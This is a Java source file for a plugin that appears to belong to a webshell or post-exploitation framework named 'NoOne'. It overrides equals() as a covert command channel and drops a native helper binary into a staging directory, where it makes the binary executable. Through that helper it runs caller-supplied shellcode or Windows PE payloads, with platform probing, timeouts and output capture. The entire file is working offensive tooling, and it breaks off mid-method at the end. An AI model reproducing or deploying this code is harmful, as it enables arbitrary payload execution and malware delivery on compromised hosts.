import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.lang.reflect.Array;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;

/**
 * NoOne isolated native helper runner (native.loader.helper v1.0.0) backing native.loader v1.0.0.
 *
 * Single top-level class, Java 1.5 compatible (major 49.0), zero inner/anonymous/synthetic classes.
 */
public final class JavaCodeExecNativeHelperPlugin implements Runnable {

    private static final int NNHP_MODE_PROBE = 1;
    private static final int NNHP_MODE_SHELLCODE = 2;
    private static final int NNHP_MODE_PE = 3;
    private static final int MAX_COMBINED_OUTPUT_BYTES = 160 * 1024;
    private static final int MAX_FILE_PAYLOAD_BYTES = 16 * 1024 * 1024;
    private static final int DEFAULT_TIMEOUT_MS = 10000;
    private static final int MAX_TIMEOUT_MS = 60000;
    private static final int MAX_HELPER_SLOTS = 2;
    private static final String HEX = "0123456789abcdef";

    private static final Method NIO_FILE_TO_PATH;
    private static final Method NIO_PATH_TO_REAL;
    private static final Method NIO_FILES_IS_SYMLINK;
    private static final Object NIO_EMPTY_LINK_OPTS;

    static {
        Method f2p = null;
        Method p2r = null;
        Method isSym = null;
        Object emptyOpts = null;
        try {
            Class pathCls = Class.forName("java.nio.file.Path");
            Class filesCls = Class.forName("java.nio.file.Files");
            Class linkOptCls = Class.forName("java.nio.file.LinkOption");
            Object opts = Array.newInstance(linkOptCls, 0);
            f2p = File.class.getMethod("toPath", new Class[0]);
            p2r = pathCls.getMethod("toRealPath", new Class[]{opts.getClass()});
            isSym = filesCls.getMethod("isSymbolicLink", new Class[]{pathCls});
            emptyOpts = opts;
        } catch (Throwable ignored) {}
        NIO_FILE_TO_PATH = f2p;
        NIO_PATH_TO_REAL = p2r;
        NIO_FILES_IS_SYMLINK = isSym;
        NIO_EMPTY_LINK_OPTS = emptyOpts;
    }

    // Dispatcher role: up to 2 staged helper slots indexed by sha256 -> Object[]{File bin, File dir, String sha}
    private volatile Object hostRef;
    private final Map helperSlots;
    private volatile File stagedHelperFile;
    private volatile String stagedHelperSha;

    // Worker roles: 1 = stream drain, 2 = process wait, 3 = timeout watchdog
    private final int role;
    private final InputStream drainIn;
    private final ByteArrayOutputStream drainOut;
    private final int[] sharedRemaining;
    private final boolean[] sharedTruncated;
    private final Object sharedLock;
    private final Process waitProc;
    private volatile boolean waitDone;
    private volatile int waitExitCode;
    private final int watchdogTimeoutMs;
    private final Object watchdogLock;
    private boolean watchdogCancelled;
    private volatile boolean watchdogFired;

    public JavaCodeExecNativeHelperPlugin() {
        this.helperSlots = new LinkedHashMap();
        this.role = 0;
        this.drainIn = null;
        this.drainOut = null;
        this.sharedRemaining = null;
        this.sharedTruncated = null;
        this.sharedLock = null;
        this.waitProc = null;
        this.watchdogTimeoutMs = 0;
        this.watchdogLock = null;
    }

    JavaCodeExecNativeHelperPlugin(
            InputStream drainIn,
            ByteArrayOutputStream drainOut,
            int[] sharedRemaining,
            boolean[] sharedTruncated,
            Object sharedLock) {
        this.helperSlots = null;
        this.role = 1;
        this.drainIn = drainIn;
        this.drainOut = drainOut;
        this.sharedRemaining = sharedRemaining;
        this.sharedTruncated = sharedTruncated;
        this.sharedLock = sharedLock;
        this.waitProc = null;
        this.watchdogTimeoutMs = 0;
        this.watchdogLock = null;
    }

    JavaCodeExecNativeHelperPlugin(Process waitProc) {
        this.helperSlots = null;
        this.role = 2;
        this.drainIn = null;
        this.drainOut = null;
        this.sharedRemaining = null;
        this.sharedTruncated = null;
        this.sharedLock = null;
        this.waitProc = waitProc;
        this.watchdogTimeoutMs = 0;
        this.watchdogLock = null;
    }

    JavaCodeExecNativeHelperPlugin(Process waitProc, int timeoutMs) {
        this.helperSlots = null;
        this.role = 3;
        this.drainIn = null;
        this.drainOut = null;
        this.sharedRemaining = null;
        this.sharedTruncated = null;
        this.sharedLock = null;
        this.waitProc = waitProc;
        this.watchdogTimeoutMs = timeoutMs;
        this.watchdogLock = new Object();
    }

    public void run() {
        if (role == 1) {
            byte[] buf = new byte[4096];
            try {
                int n;
                while ((n = drainIn.read(buf)) >= 0) {
                    if (n == 0) continue;
                    synchronized (sharedLock) {
                        int rem = sharedRemaining[0];
                        if (rem <= 0) {
                            sharedTruncated[0] = true;
                        } else if (n > rem) {
                            drainOut.write(buf, 0, rem);
                            sharedRemaining[0] = 0;
                            sharedTruncated[0] = true;
                        } else {
                            drainOut.write(buf, 0, n);
                            sharedRemaining[0] = rem - n;
                        }
                    }
                }
            } catch (Throwable ignored) {}
            return;
        }
        if (role == 2) {
            try {
                waitExitCode = waitProc.waitFor();
            } catch (Throwable t) {
                waitExitCode = -1;
            } finally {
                waitDone = true;
            }
            return;
        }
        if (role == 3) {
            long deadline = System.currentTimeMillis() + (long) watchdogTimeoutMs;
            synchronized (watchdogLock) {
                while (!watchdogCancelled) {
                    long rem = deadline - System.currentTimeMillis();
                    if (rem <= 0L) break;
                    try {
                        watchdogLock.wait(rem);
                    } catch (InterruptedException ie) {
                        break;
                    }
                }
                if (watchdogCancelled) return;
                watchdogFired = true;
            }
            killProcessTree(waitProc);
        }
    }

    private void cancelWatchdog() {
        if (watchdogLock == null) return;
        synchronized (watchdogLock) {
            watchdogCancelled = true;
            watchdogLock.notifyAll();
        }
    }

    public boolean equals(Object obj) {
        if (obj == this) return true;
        if (!(obj instanceof Object[])) return false;
        Object[] ctx = (Object[]) obj;
        if (ctx.length < 1 || !(ctx[0] instanceof String)) return false;
        String cmd = (String) ctx[0];
        if ("host_bind".equals(cmd)) {
            if (ctx.length >= 2) this.hostRef = ctx[1];
            return true;
        }
        if ("close".equals(cmd)) {
            cleanupHelper();
            return true;
        }
        if ("exec".equals(cmd) && ctx.length >= 3 && ctx[1] instanceof Map && ctx[2] instanceof Map) {
            runExec((Map) ctx[1], (Map) ctx[2]);
            return true;
        }
        return false;
    }

    private synchronized void cleanupHelper() {
        if (helperSlots != null) {
            for (Iterator it = helperSlots.values().iterator(); it.hasNext();) {
                Object[] slot = (Object[]) it.next();
                if (slot != null && slot.length > 1 && slot[1] instanceof File) {
                    deleteRecursive((File) slot[1]);
                }
            }
            helperSlots.clear();
        }
        stagedHelperFile = null;
        stagedHelperSha = null;
    }

    private synchronized boolean hasAnyStagedHelper() {
        if (stagedHelperFile != null && stagedHelperFile.isFile()) return true;
        if (helperSlots != null) {
            for (Iterator it = helperSlots.values().iterator(); it.hasNext();) {
                Object[] slot = (Object[]) it.next();
                if (slot != null && slot[0] instanceof File && ((File) slot[0]).isFile()) {
                    stagedHelperFile = (File) slot[0];
                    stagedHelperSha = String.valueOf(slot[2]);
                    return true;
                }
            }
        }
        return false;
    }

    private void runExec(Map args, Map out) {
        long started = System.currentTimeMillis();
        try {
            String action = argString(args, "action", "native_status").trim().toLowerCase();
            if ("native_status".equals(action)) {
                boolean has = hasAnyStagedHelper();
                out.put("ok", "1");
                out.put("helper_staged", has ? "1" : "0");
                out.put("helper_path", (has && stagedHelperFile != null) ? stagedHelperFile.getPath() : "");
                out.put("helper_sha256", (has && stagedHelperSha != null) ? stagedHelperSha : "");
                return;
            }
            if ("native_probe".equals(action)) {
                handleProbe(args, out);
                return;
            }
            if ("exec_shellcode".equals(action)) {
                handleExecShellcode(args, out);
                return;
            }
            if ("exec_pe".equals(action)) {
                handleExecPE(args, out);
                return;
            }
            if ("inspect_pe_file".equals(action)) {
                handleInspectPEFile(args, out);
                return;
            }
            setErr(out, "invalid_action", "unsupported native helper action: " + action);
        } catch (Throwable t) {
            setErr(out, "helper_error", t.getClass().getName() + ": " + String.valueOf(t.getMessage()));
        } finally {
            if (!out.containsKey("duration_ms")) {
                out.put("duration_ms", String.valueOf(System.currentTimeMillis() - started));
            }
        }
    }

    private String resolveStagingPath(Map args, Map out) {
        String allowedRootsRaw = extractAllowedRoots(args);
        boolean restricted = hasAllowedRoots(allowedRootsRaw);
        String reqStaging = argString(args, "staging_dir", "").trim();
        if (reqStaging.length() == 0) {
            reqStaging = argString(args, "staging_path", "").trim();
        }
        if (restricted) {
            if (reqStaging.length() > 0) {
                String canon = canonicalizeWithinAllowedRoots(reqStaging, allowedRootsRaw);
                if (canon == null) {
                    setErr(out, "path_not_allowed", "staging_dir outside allowed_roots: " + reqStaging);
                    return null;
                }
                return canon;
            }
            File selected = selectAllowedRootStaging(allowedRootsRaw);
            if (selected == null) {
                setErr(out, "path_not_allowed", "no valid staging directory within allowed_roots");
                return null;
            }
            return selected.getPath();
        }
        String raw = reqStaging.length() > 0 ? reqStaging : System.getProperty("java.io.tmpdir", "");
        String canon = canonicalizePath(raw);
        return canon != null ? canon : raw;
    }

    private synchronized File ensureHelperStaged(Map args, Map out) throws Exception {
        String allowedRootsRaw = extractAllowedRoots(args);
        boolean restricted = hasAllowedRoots(allowedRootsRaw);
        String staging = resolveStagingPath(args, out);
        if (staging == null) {
            return null;
        }

        byte[] helperBytes = args.get("helper_bytes") instanceof byte[] ? (byte[]) args.get("helper_bytes") : null;
        String helperSha = argString(args, "helper_sha256", "").trim().toLowerCase();
        String actualSha = "";
        if (helperBytes != null && helperBytes.length > 0) {
            actualSha = sha256Hex(helperBytes).toLowerCase();
            if (helperSha.length() > 0 && !helperSha.equalsIgnoreCase(actualSha)) {
                setErr(out, "digest_mismatch", "native helper sha256 mismatch");
                return null;
            }
        }
        String lookupSha = actualSha.length() > 0 ? actualSha : (helperSha.length() > 0 ? helperSha : (stagedHelperSha != null ? stagedHelperSha : ""));
        if (lookupSha.length() > 0 && helperSlots != null) {
            Object[] existing = (Object[]) helperSlots.get(lookupSha);
            if (existing != null && existing[0] instanceof File) {
                File cachedBin = (File) existing[0];
                if (cachedBin.isFile()) {
                    String curBinPath = canonicalizePath(cachedBin.getPath());
                    boolean okLoc = curBinPath != null && pathWithinRoot(curBinPath, staging);
                    if (okLoc && restricted && canonicalizeWithinAllowedRoots(curBinPath, allowedRootsRaw) == null) {
                        okLoc = false;
                    }
                    if (okLoc) {
                        helperSlots.remove(lookupSha);
                        helperSlots.put(lookupSha, existing);
                        stagedHelperFile = cachedBin;
                        stagedHelperSha = lookupSha;
                        return cachedBin;
                    }
                } else {
                    helperSlots.remove(lookupSha);
                }
            }
        }

        if (helperBytes == null || helperBytes.length == 0) {
            setErr(out, "helper_not_available", "helper_bytes required to stage isolated native helper");
            return null;
        }

        File baseDir = new File(staging);
        if (!baseDir.isDirectory() || !probeWritable(baseDir)) {
            setErr(out, "staging_not_writable", "staging directory is not writable: " + staging);
            return null;
        }
        if (isLinuxNoExec(baseDir)) {
            setErr(out, "staging_noexec", "staging directory is mounted noexec: " + staging);
            return null;
        }

        String hostId = "host";
        Object host = hostRef;
        if (host != null) {
            Object[] hid = new Object[1];
            try { host.equals(new Object[]{"host_id", hid}); } catch (Throwable ignored) {}
            if (hid[0] != null) hostId = String.valueOf(hid[0]);
        }
        File dir = new File(baseDir, "noone-helper-" + hostId + "-" + randomHex(3));
        if (!dir.mkdirs() && !dir.isDirectory()) {
            setErr(out, "staging_not_writable", "cannot create helper staging dir: " + dir.getPath());
            return null;
        }
        String canonDir = canonicalizePath(dir.getPath());
        if (canonDir != null) {
            dir = new File(canonDir);
        }
        boolean isWin = "windows".equals(normalizeOs(System.getProperty("os.name", "")));
        String fname = isWin ? "noone-native-helper.exe" : "noone-native-helper";
        File bin = new File(dir, fname);
        FileOutputStream fos = new FileOutputStream(bin);
        try {
            fos.write(helperBytes);
        } finally {
            fos.close();
        }
        if (!isWin) {
            boolean chmodOk = false;
            try {
                Method m = File.class.getMethod("setExecutable", new Class[]{Boolean.TYPE, Boolean.TYPE});
                Object r = m.invoke(bin, new Object[]{Boolean.TRUE, Boolean.TRUE});
                chmodOk = Boolean.TRUE.equals(r);
            } catch (Throwable ignored) {}
            if (!chmodOk) {
                try {
                    Process cp = Runtime.getRuntime().exec(new String[]{"chmod", "700", bin.getPath()});
                    cp.waitFor();
                } catch (Throwable ignored) {}
            }
        }
        if (host != null) {
            try { host.equals(new Object[]{"register_temp_dir", dir}); } catch (Throwable ignored) {}
        }

        if (helperSlots != null) {
            Object[] replaced = (Object[]) helperSlots.remove(actualSha);
            if (replaced != null && replaced.length > 1 && replaced[1] instanceof File) {
                deleteRecursive((File) replaced[1]);
            }
            while (helperSlots.size() >= MAX_HELPER_SLOTS) {
                Iterator it = helperSlots.entrySet().iterator();
                if (!it.hasNext()) break;
                Map.Entry oldest = (Map.Entry) it.next();
                Object[] evicted = (Object[]) oldest.getValue();
                it.remove();
                if (evicted != null && evicted.length > 1 && evicted[1] instanceof File) {
                    deleteRecursive((File) evicted[1]);
                }
            }
            helperSlots.put(actualSha, new Object[]{bin, dir, actualSha});
        }
        stagedHelperFile = bin;
        stagedHelperSha = actualSha;
        return bin;
    }

    private void handleProbe(Map args, Map out) throws Exception {
        String staging = resolveStagingPath(args, out);
        if (staging == null) return;

        String osName = System.getProperty("os.name", "");
        String osArch = System.getProperty("os.arch", "");
        String normOs = normalizeOs(osName);
        String normArch = normalizeArch(osArch);
        String bits = detectBits(osArch);
        File stagingDir = new File(staging);
        boolean writable = probeWritable(stagingDir);
        boolean noExec = isLinuxNoExec(stagingDir);
        boolean hasStaged = hasAnyStagedHelper();

        out.put("ok", "1");
        out.put("os_name", osName);
        out.put("os_arch", osArch);
        out.put("target_os", normOs);
        out.put("target_arch", normArch);
        out.put("target_bits", bits);
        out.put("staging_dir", staging);
        out.put("staging_writable", writable ? "1" : "0");
        out.put("staging_noexec", noExec ? "1" : "0");
        out.put("helper_staged", hasStaged ? "1" : "0");

        if (isTrue(argString(args, "verify_helper", "0")) || args.get("helper_bytes") instanceof byte[]) {
            File bin = ensureHelperStaged(args, out);
            if (bin == null) return;
            runHelperFrame(bin, NNHP_MODE_PROBE, 0, 0, new byte[0], new byte[0], 5000, out);
            out.put("helper_path", bin.getPath());
            out.put("helper_sha256", stagedHelperSha);
            out.put("helper_staged", "1");
        }
    }

    private void handleExecShellcode(Map args, Map out) throws Exception {
        String targetOs = normalizeOs(System.getProperty("os.name", ""));
        String targetArch = normalizeArch(System.getProperty("os.arch", ""));
        String targetBits = detectBits(System.getProperty("os.arch", ""));
        String declOs = normalizeOs(argString(args, "declared_os", ""));
        String declArch = normalizeArch(argString(args, "declared_arch", ""));
        String declBits = argString(args, "declared_bits", "").trim();

        if (declOs.length() == 0 || declArch.length() == 0 || declBits.length() == 0) {
            setErr(out, "platform_mismatch", "declared_os, declared_arch, and declared_bits are required");
            return;
        }
        if (!targetOs.equals(declOs) || !targetArch.equals(declArch) || !targetBits.equals(declBits)) {
            setErr(out, "platform_mismatch",
                    "declared triple " + declOs + "/" + declArch + "/" + declBits +
                    " does not match target " + targetOs + "/" + targetArch + "/" + targetBits);
            return;
        }

        byte[] payload = resolvePayload(args, out);
        if (payload == null) return;
        File bin = ensureHelperStaged(args, out);
        if (bin == null) return;
        int entryOffset = parseInt(argString(args, "entry_offset", "0"), 0);
        byte[] argBytes = args.get("arg_bytes") instanceof byte[] ? (byte[]) args.get("arg_bytes") : utf8Bytes(argString(args, "arg_text", ""));
        int timeoutMs = parseTimeoutMs(argString(args, "timeout_ms", ""));
        runHelperFrame(bin, NNHP_MODE_SHELLCODE, 0, entryOffset, payload, argBytes, timeoutMs, out);
        out.put("execution_mode", "helper");
        out.put("payload_bytes", String.valueOf(payload.length));
    }

    private void handleInspectPEFile(Map args, Map out) throws Exception {
        String path = argString(args, "payload_path", "").trim();
        if (path.length() == 0) {
            path = argString(args, "path", "").trim();
        }
        if (path.length() == 0 || path.indexOf('\0') >= 0) {
            setErr(out, "invalid_argument", "valid payload_path is required");
            return;
        }
        String allowedRootsRaw = extractAllowedRoots(args);
        if (hasAllowedRoots(allowedRootsRaw)) {
            String canon = canonicalizeWithinAllowedRoots(path, allowedRootsRaw);
            if (canon == null) {
                setErr(out, "path_not_allowed", "PE payload path outside allowed_roots: " + path);
                return;
            }
            path = canon;
        } else {
            String canon = canonicalizePath(path);
            if (canon != null) path = canon;
        }
        File f = new File(path);
        if (!f.isFile()) {
            setErr(out, "not_found", "payload file not found: " + path);
            return;
        }
        long fileLen = f.length();
        if (fileLen <= 0L || fileLen > (long) MAX_FILE_PAYLOAD_BYTES) {
            setErr(out, "payload_too_large", "payload file size " + fileLen + " exceeds 16 MiB limit");
            return;
        }
        byte[] hdr = new byte[(int) Math.min(fileLen, 4096L)];
        FileInputStream fis = new FileInputStream(f);
        int hdrRead = 0;
        try {
            while (hdrRead < hdr.length) {
                int n = fis.read(hdr, hdrRead, hdr.length - hdrRead);
                if (n < 0) break;
                hdrRead += n;
            }
        } finally {
            fis.close();
        }
        if (hdrRead < 64 || hdr[0] != 'M' || hdr[1] != 'Z') {
            setErr(out, "invalid_payload", "missing MZ header in PE image");
            return;
        }
        long peOff = ((long) (hdr[60] & 0xFF))
                | ((long) (hdr[61] & 0xFF) << 8)
                | ((long) (hdr[62] & 0xFF) << 16)
                | ((long) (hdr[63] & 0xFF) << 24);
        if (peOff <= 0L || peOff + 6L > fileLen) {
            setErr(out, "invalid_payload", "invalid e_lfanew offset in PE image");
            return;
        }
        byte[] sig = new byte[6];
        if (peOff + 6L <= (long) hdrRead) {
            System.arraycopy(hdr, (int) peOff, sig, 0, 6);
        } else {
            FileInputStream fis2 = new FileInputStream(f);
            try {
                long skipped = 0L;
                while (skipped < peOff) {
                    long s = fis2.skip(peOff - skipped);
                    if (s <= 0L) {
                        if (fis2.read() < 0) break;
                        skipped += 1L;
                    } else {
                        skipped += s;
                    }
                }
                int got = 0;
                while (got < 6) {
                    int n = fis2.read(sig, got, 6 - got);
                    if (n < 0) break;
                    got += n;
                }
                if (got < 6) {
                    setErr(out, "invalid_payload", "truncated PE signature");
                    return;
                }
            } finally {
                fis2.close();
            }
        }
        if (sig[0] != 'P' || sig[1] != 'E' || sig[2] != 0 || sig[3] != 0) {
            setErr(out, "invalid_payload", "missing PE signature");
            return;
        }
        int machine = (sig[4] & 0xFF) | ((sig[5] & 0xFF) << 8);
        if (machine == 0x8664) {
            out.put("ok", "1");
            out.put("pe_arch", "x86_64");
            return;
        }
        if (machine == 0x014c) {
            out.put("ok", "1");
            out.put("pe_arch", "x86");
            return;
        }
        setErr(out, "unsupported_platform", "unsupported PE machine 0x" + Integer.toHexString(machine));
    }

    private void handleExecPE(Map args, Map out) throws Exception {
        String targetOs = normalizeOs(System.getProperty("os.name", ""));
        if (!"windows".equals(targetOs)) {
            setErr(out, "unsupported_platform", "Windows PE execution requires a Windows target JVM (detected: " + targetOs + ")");
            return;
        }
        byte[] payload = resolvePayload(args, out);
        if (payload == null) return;
        File bin = ensureHelperStaged(args, out);
        if (bin == null) return;
        String exportName = argString(args, "export_name", "").trim();
        String argText = argString(args, "arg_text", "");
        byte[] argBytes = exportName.length() > 0 ? utf8Bytes(exportName) : new byte[0];
        int flags = exportName.length() > 0 ? 2 : 0;
        int timeoutMs = parseTimeoutMs(argString(args, "timeout_ms", ""));
        runHelperFrame(bin, NNHP_MODE_PE, flags, 0, payload, argBytes, timeoutMs, out);
        out.put("execution_mode", "helper");
        out.put("payload_bytes", String.valueOf(payload.length));
        if (argText.length() > 0) {
            out.put("arg_text_supported", "0");
            out.put("arg_text_note", "NNHP v1 PE mode only carries export_name in the arg frame; PE command-line arg_text is not forwarded to the PE entrypoint");
        }
    }

    private byte[] resolvePayload(Map args, Map out) throws Exception {
        if (args.get("payload") instanceof byte[]) {
            byte[] p = (byte[]) args.get("payload");
            if (p.length == 0 || p.length > MAX_FILE_PAYLOAD_BYTES) {
                setErr(out, "payload_too_large", "payload size out of bounds (1.." + MAX_FILE_PAYLOAD_BYTES + ")");
                return null;
            }
            return p;
        }
        String path = argString(args, "payload_path", "").trim();
        if (path.length() > 0) {
            if (path.indexOf('\0') >= 0) {
                setErr(out, "invalid_argument", "NUL byte in payload_path");
                return null;
            }
            String allowedRootsRaw = extractAllowedRoots(args);
            if (hasAllowedRoots(allowedRootsRaw)) {
                String canon = canonicalizeWithinAllowedRoots(path, allowedRootsRaw);
                if (canon == null) {
                    setErr(out, "path_not_allowed", "payload_path outside allowed_roots: " + path);
                    return null;
                }
                path = canon;
            } else {
                String canon = canonicalizePath(path);
                if (canon != null) path = canon;
            }
            File f = new File(path);
            if (!f.isFile()) {
                setErr(out, "not_found", "payload file not found: " + path);
                return null;
            }
            long len = f.length();
            if (len <= 0L || len > (long) MAX_FILE_PAYLOAD_BYTES) {
                setErr(out, "payload_too_large", "payload file size " + len + " exceeds 16 MiB limit");
                return null;
            }
            ByteArrayOutputStream bos = new ByteArrayOutputStream((int) len);
            FileInputStream fis = new FileInputStream(f);
            try {
                byte[] buf = new byte[8192];
                int n;
                while ((n = fis.read(buf)) >= 0) bos.write(buf, 0, n);
            } finally {
                fis.close();
            }
            return bos.toByteArray();
        }
        setErr(out, "invalid_argument", "payload bytes or payload_path required");
        return null;
    }

    private void runHelperFrame(File bin, int mode, int flags, int entryOffset, byte[] payload, byte[] argBytes, int timeoutMs, Map out) throws Exception {
        ProcessBuilder pb = new ProcessBuilder(new String[]{bin.getPath()});
        Process proc = pb.start();
        long deadline = System.currentTimeMillis() + (long) timeoutMs;

        ByteArrayOutputStream stdoutBuf = new ByteArrayOutputStream();
        ByteArrayOutputStream stderrBuf = new ByteArrayOutputStream();
        int[] sharedRem = new int[]{MAX_COMBINED_OUTPUT_BYTES};
        boolean[] sharedTrunc = new boolean[]{false};
        Object sharedLock = new Object();

        Thread tOut = new Thread(new JavaCodeExecNativeHelperPlugin(proc.getInputStream(), stdoutBuf, sharedRem, sharedTrunc, sharedLock), "noone-helper-stdout");
        Thread tErr = new Thread(new JavaCodeExecNativeHelperPlugin(proc.getErrorStream(), stderrBuf, sharedRem, sharedTrunc, sharedLock), "noone-helper-stderr");
        JavaCodeExecNativeHelperPlugin waiter = new JavaCodeExecNativeHelperPlugin(proc);
        Thread tWait = new Thread(waiter, "noone-helper-wait");
        JavaCodeExecNativeHelperPlugin watchdog = new JavaCodeExecNativeHelperPlugin(proc, timeoutMs);
        Thread tDog = new Thread(watchdog, "noone-helper-watchdog");
        tOut.setDaemon(true);
        tErr.setDaemon(true);
        tWait.setDaemon(true);
        tDog.setDaemon(true);
        tOut.start();
        tErr.start();
        tWait.start();
        tDog.start();

        OutputStream stdin = proc.getOutputStream();
        try {
            byte[] hdr = new byte[20];
            hdr[0] = 'N'; hdr[1] = 'N'; hdr[2] = 'H'; hdr[3] = 'P';
            hdr[4] = 1;
            hdr[5] = (byte) mode;
            writeBE16(hdr, 6, flags);
            writeBE32(hdr, 8, entryOffset);
            writeBE32(hdr, 12, payload.length);
            writeBE32(hdr, 16, argBytes.length);
            stdin.write(hdr);
            if (payload.length > 0) stdin.write(payload);
            if (argBytes.length > 0) stdin.write(argBytes);
            stdin.flush();
        } catch (Throwable ignored) {
        } finally {
            try { stdin.close(); } catch (Throwable ignored) {}
        }

        long remWait = deadline - System.currentTimeMillis();
        if (remWait > 0L) {
            try {
                tWait.join(remWait);
            } catch (InterruptedException ie) {
                Thread.currentThread().interrupt();
            }
        } else if (!waiter.waitDone) {
            try {
                tWait.join(1L);
            } catch (InterruptedException ie) {
                Thread.currentThread().interrupt();
            }
        }
        watchdog.cancelWatchdog();

        boolean timedOut = !waiter.waitDone || watchdog.watchdogFired;
        int exitCode = -1;
        if (timedOut) {
            killProcessTree(proc);
            try { tWait.join(500L); } catch (Throwable ignored) {}
        } else {
            exitCode = waiter.waitExitCode;
        }
        try { tOut.join(500L); } catch (Throwable ignored) {}
        try { tErr.join(500L); } catch (Throwable ignored) {}

        String stdoutStr = bytesToUtf8(stdoutBuf.toByteArray());
        String stderrStr = bytesToUtf8(stderrBuf.toByteArray());
        boolean isWin = "windows".equals(normalizeOs(System.getProperty("os.name", "")));
        boolean isProtocolExit = (exitCode >= 64 && exitCode <= 68);
        boolean crashed;
        if (timedOut || isProtocolExit) {
            crashed = false;
        } else if (isWin) {
            crashed = (exitCode < 0);
        } else {
            crashed = (exitCode < 0 || exitCode >= 128);
        }

        out.put("exit_code", String.valueOf(exitCode));
        out.put("stdout", stdoutStr);
        out.put("stderr", stderrStr);
        out.put("truncated", sharedTrunc[0] ? "1" : "0");
        out.put("timed_out", timedOut ? "1" : "0");
        out.put("crashed", crashed ? "1" : "0");
        out.put("output_bytes", String.valueOf(stdoutBuf.size() + stderrBuf.size()));

        if (timedOut) {
            setErr(out, "execution_timeout", "isolated helper timed out after " + timeoutMs + " ms and was terminated");
            return;
        }

        String[] parsedErr = scanNnhpErrorLine(stderrStr);
        if (parsedErr != null) {
            setErr(out, parsedErr[0], parsedErr[1]);
            return;
        }
        if (isProtocolExit) {
            String mapped = mapProtocolExitCode(exitCode);
            String msg = stderrStr.trim().length() > 0 ? stderrStr.trim() : ("helper exited with protocol error code " + exitCode);
            setErr(out, mapped, msg);
            return;
        }
        out.put("ok", "1");
    }

    private static String[] scanNnhpErrorLine(String stderrStr) {
        if (stderrStr == null || stderrStr.indexOf("NNHP_ERR:") < 0) return null;
        String[] lines = stderrStr.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String ln = lines[i].trim();
            int pos = ln.indexOf("NNHP_ERR:");
            if (pos < 0) continue;
            String rest = ln.substring(pos + 9);
            int c1 = rest.indexOf(':');
            if (c1 > 0) {
                String ec = rest.substring(0, c1).trim();
                String em = rest.substring(c1 + 1).trim();
                if (ec.length() > 0) {
                    return new String[]{ec, em.length() > 0 ? em : ec};
                }
            } else if (rest.trim().length() > 0) {
                String ec = rest.trim();
                return new String[]{ec, ec};
            }
        }
        return null;
    }

    private static String mapProtocolExitCode(int exitCode) {
        if (exitCode == 64) return "unsupported_platform";
        if (exitCode == 65) return "bad_frame";
        if (exitCode == 66) return "invalid_payload";
        if (exitCode == 67) return "mem_protect";
        if (exitCode == 68) return "pe_import_failed";
        return "helper_error";
    }

    private static void killProcessTree(Process proc) {
        if (proc == null) return;
        try {
            if (!"windows".equals(normalizeOs(System.getProperty("os.name", "")))) {
                long pid = extractUnixPid(proc);
                if (pid > 1L) {
                    try {
                        Process kp = Runtime.getRuntime().exec(new String[]{"kill", "-KILL", "--", "-" + pid});
                        kp.waitFor();
                    } catch (Throwable ignored) {}
                }
            }
        } catch (Throwable ignored) {}
        boolean forced = false;
        try {
            Method df = Process.class.getMethod("destroyForcibly", new Class[0]);
            df.invoke(proc, new Object[0]);
            forced = true;
        } catch (Throwable ignored) {}
        if (!forced) {
            try { proc.destroy(); } catch (Throwable ignored) {}
        }
        try { proc.getOutputStream().close(); } catch (Throwable ignored) {}
        try { proc.getInputStream().close(); } catch (Throwable ignored) {}
        try { proc.getErrorStream().close(); } catch (Throwable ignored) {}
    }

    private static long extractUnixPid(Process proc) {
        if (proc == null) return -1L;
        try {
            Method m = Process.class.getMethod("pid", new Class[0]);
            Object v = m.invoke(proc, new Object[0]);
            if (v instanceof Number) return ((Number) v).longValue();
        } catch (Throwable ignored) {}
        try {
            Field f = proc.getClass().getDeclaredField("pid");
            f.setAccessible(true);
            Object v = f.get(proc);
            if (v instanceof Number) return ((Number) v).longValue();
        } catch (Throwable ignored) {}
        return -1L;
    }

    // ==================== Canonical Path & Allowed Roots Helpers ====================

    private static File selectAllowedRootStaging(String allowedRootsRaw) {
        if (!hasAllowedRoots(allowedRootsRaw)) return null;
        List candidates = new ArrayList();
        String[] lines = allowedRootsRaw.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            String line = lines[i].trim();
            if (line.length() == 0) continue;
            String canon = canonicalizePath(line);
            if (canon != null) {
                candidates.add(new File(canon));
            }
        }
        for (int i = 0; i < candidates.size(); i++) {
            File f = (File) candidates.get(i);
            if (f.isDirectory() && probeWritable(f)) return f;
        }
        if (!candidates.isEmpty()) return (File) candidates.get(0);
        return null;
    }

    private static String extractAllowedRoots(Map args) {
        if (args == null) return "";
        Object v = args.get("allowed_roots");
        if (v == null) return "";
        if (v instanceof List) {
            List l = (List) v;
            StringBuffer sb = new StringBuffer();
            for (int i = 0; i < l.size(); i++) {
                Object item = l.get(i);
                if (item == null) continue;
                if (sb.length() > 0) sb.append('\n');
                Object raw = item;
                if (raw instanceof byte[]) {
                    sb.append(bytesToUtf8((byte[]) raw));
                } else {
                    sb.append(String.valueOf(raw));
                }
            }
            return sb.toString();
        }
        if (v instanceof byte[]) return bytesToUtf8((byte[]) v);
        return String.valueOf(v);
    }

    private static boolean hasAllowedRoots(String allowedRootsRaw) {
        if (allowedRootsRaw == null) return false;
        String[] lines = allowedRootsRaw.split("\\r?\\n");
        for (int i = 0; i < lines.length; i++) {
            if (lines[i].trim().length() > 0) return true;
        }
        return false;
    }

    private static boolean isExplicitAbsolutePath(String p) {
        if (p == null) return false;
        String s = p.trim();
        if (s.length() == 0) return false;
        if (s.startsWith("/") || s.startsWith("\\\\")) return true;
        if (s.length() >= 3 && Character.isLetter(s.charAt(0)) && s.charAt(1) == ':'
                && (s.charAt(2) == '\\' || s.charAt(2) == '/')) {
            return true;
        }
        return new File(s).isAbsolute();
    }

    private static boolean nioIsSymbolicLink(File f) {
        if (NIO_FILE_TO_PATH != null && NIO_FILES_IS_SYMLINK != null && f != null) {
            try {
                Object p = NIO_FILE_TO_PATH.invoke(f, new Object[0]);
                return Boolean.TRUE.equals(NIO_FILES_IS_SYMLINK.invoke(null, new Object[]{p}));
            } catch (Throwable ignored) {}
        }
        return false;
    }

    private static String tryRealOrCanonicalExisting(File f) {
        if (f == null) return null;
